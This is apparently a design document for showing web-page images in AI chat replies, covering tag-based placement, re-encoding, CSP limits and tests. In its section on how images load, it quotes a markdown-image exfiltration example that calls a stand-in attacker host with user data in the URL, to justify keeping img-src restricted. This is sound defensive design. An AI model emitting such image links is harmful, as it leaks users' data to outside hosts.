# Images in chat replies

A reply that used `web_search` or `read_webpage` can show images from the pages it read, placed next to the paragraph they illustrate. Loop engine only.

The rule is the one maps follow: the model chooses *whether and where*, code decides *what*. The model never writes an image address and is never shown one.

## How a picture gets into a reply

```
page HTML ──► images_in_html ──► ImageShelf.offer ──► tool result ──► model writes ──► ImageShelf.place ──► chat UI
              candidates with     download, check,     "img2: figure…   [[image:img2]]   ![alt](/api/v1/       loads bytes and
              the page's own      re-encode; a tag     caption: …"      on its own line  chat-images/<id>)     caption by id
              caption / alt       only if it passed                                      + row saved
```

1. **Find** (`adapters/outbound/web/page_images.py`). When the reader fetches a page it also lists the images in the page's main content, each with the text the page gives for it: `<figcaption>`, else `alt`. Nothing is downloaded yet. For an arXiv paper the figures are in the PDF, so `paper_figures` reuses the Deep Research extractor (`research/source_figures.py`), which pairs each figure with the paper's "Figure N:" caption.
2. **Offer** (`adapters/outbound/llm/images.py`, `ImageShelf.offer`). A few candidates are downloaded, checked and re-encoded. Each one that passes gets a tag (`img1`, `img2`, …) and one line in the tool result: tag, kind, source page, and the page's caption inside the `<untrusted>` block. A candidate that fails gets no tag, so the model only hears about images that can really be shown. If none can, the result says so.
3. **Place.** The model writes `[[image:img2]]` on its own line after the paragraph the image belongs to.
4. **Resolve** (`ImageShelf.place`, called from `run_chat_loop`). Each known tag becomes `![alt](/api/v1/chat-images/<id>)` with a random 32-character id made in code. Removed: unknown tags, repeats, tags past the limit, and any markdown or HTML image the model wrote itself, whatever it points at. Only the placed images are saved (`chat_images` table); if saving fails the reply goes out with no images.
5. **Draw** (`frontend/src/lib/chatImages.ts`, `ChatImage.tsx`). The UI draws only that exact shape. It fetches the bytes and the caption by id with the user's token; any other image in a reply is not drawn.

The turn's trace gets a note for each tool call listing the images that were offered, and one at the end listing what was placed, what was removed and why. An offer with no placement means the model chose not to use them.

The tool result and the loop's instructions ask the model to show an image when one fits what it is describing. The first version only permitted it ("none is a fine choice") and the model then used none.

## Decisions and their trade-offs

**Where images come from: pages the turn read, not the search provider's image results.**
An image from a page the model read comes with that page's caption and sits beside text the reply is already citing. Image-search results are detached from any text the model saw, their "captions" are page titles, and their relevance is unchecked. The cost: fewer images. A page that blocks bots, or that only renders with JavaScript, offers none.

**How the reply refers to an image: a tag handed out by the tool.**
The alternative is letting the model write `![](url)` and validating the URL afterwards. That needs an allow-list of every URL seen in the turn and still lets the model pick any image on any page it read. With a tag, the set of things the model can say is exactly the set of images that passed the checks. The cost: tags mean nothing in a later turn, so the model cannot show an earlier image again unless a tool offers it again. History shows the model `[image shown: <alt>]`, not the address.

**How images load: the backend keeps a checked copy and serves it from the app's own origin.**
Hot-linking would need `img-src` opened to every host on the web, which re-opens the exfiltration route the CSP closes (`![](https://attacker/?q=<data>)`) and tells every image host the user's IP address and when they read the reply. Serving a copy keeps `img-src 'self'` unchanged. The costs are real: download time during the tool call (a shared 6 second budget, 12 for a paper's PDF), bandwidth and database storage (at most 1.5 MB per image, three per reply), and the app now holds a copy of someone else's picture. It is shown with a credit and a link to its page, to its owner's account only, but it is still a copy, which hot-linking is not. This is an image copy for an `<img>`; it is not a page proxy and removes no frame headers.

**Captions: from the source or not at all.**
The caption under an image is the page's `<figcaption>` or `alt` text, or the paper's own caption, stored when the image is offered, and the source link is the page it came from. The model is told not to write captions and the UI reads the caption from the saved row, not from the reply. A figure from technical work (a paper site, or wording such as "Figure 3", "chart", "diagram") with no caption is **left out**: a chart without its caption invites the surrounding prose to act as one, and that prose is the model's. A plain photo with no description is offered only when it is the page's declared lead image (`og:image`), and is shown with the source alone.

**Limits.**

| Limit | Value | Where |
|---|---|---|
| Images in one reply | 3 | `MAX_IMAGES_PER_REPLY`; the UI enforces the same number |
| Downloads per tool call / per turn | 4 / 8 | `MAX_OFFERED_PER_CALL`, `MAX_OFFERED_PER_TURN` |
| Download size | 4 MB, read in pieces | `MAX_DOWNLOAD_BYTES` |
| Types accepted | JPEG, PNG, GIF (first frame), WebP, by the file's first bytes; never SVG | `sniff_format` |
| Types stored and served | PNG or JPEG only, re-encoded, at most 1280 px wide and 1.5 MB | `reencode` |
| Smallest / shape | 240 × 160 px; no side more than 3.5 × the other | `MIN_WIDTH`, `MAX_ASPECT` |

Re-encoding is the main check: decoding proves the file is an image, and writing it out again drops metadata (camera location included) and anything appended to the file. Downloads go through the same public-address guard and robots.txt check as page reads.

**When an image fails.** One that fails to download or decode is never offered. One that cannot be saved is taken out of the reply. One that later fails to load in the browser (deleted, signed out) shows a single line, "Image unavailable", with its description and source, never a broken-image icon.

## Which engine

The loop engine only. The state machine writes its reply in a separate step that does not see tool results as a list it can point into, and group chats run on it; adding the tag contract there would mean a second implementation for an engine the 1:1 chat is moving away from. FSM replies and group chats show no images. `CHAT_IMAGES=false` turns the feature off; evals and tests run without a store and so without images.

## Limits of the design

- Relevance is the model's judgement. The checks prove an image is a real picture from a page the turn read, not that it illustrates the paragraph it was put under.
- "Technical figure" is a rule of thumb (site list plus wording). A chart on a general news site with alt text that never says "chart" is treated as a photo, and shown with that alt text as its caption.
- Pages rendered in the headless browser report no images; only plain fetches do.
- Paper figures work for arXiv only, and only for raster figures the extractor can pair with a caption.
- While a reply streams, tags are hidden and the pictures appear when the reply is complete.
- Images are deleted with their conversation. There is no other clean-up and no per-user storage cap yet.
- No live eval covers image use yet (how often the model places one, and whether it fits).

## Tests

`tests/unit/tools/test_page_images.py` (what a page offers, what a file must be, the download checks, the PDF reuse) and `tests/unit/chat/test_images.py` (offering, placing, refusals, saving, the whole turn with a scripted model, owner-only storage, and that the UI source uses the same shape and limit).
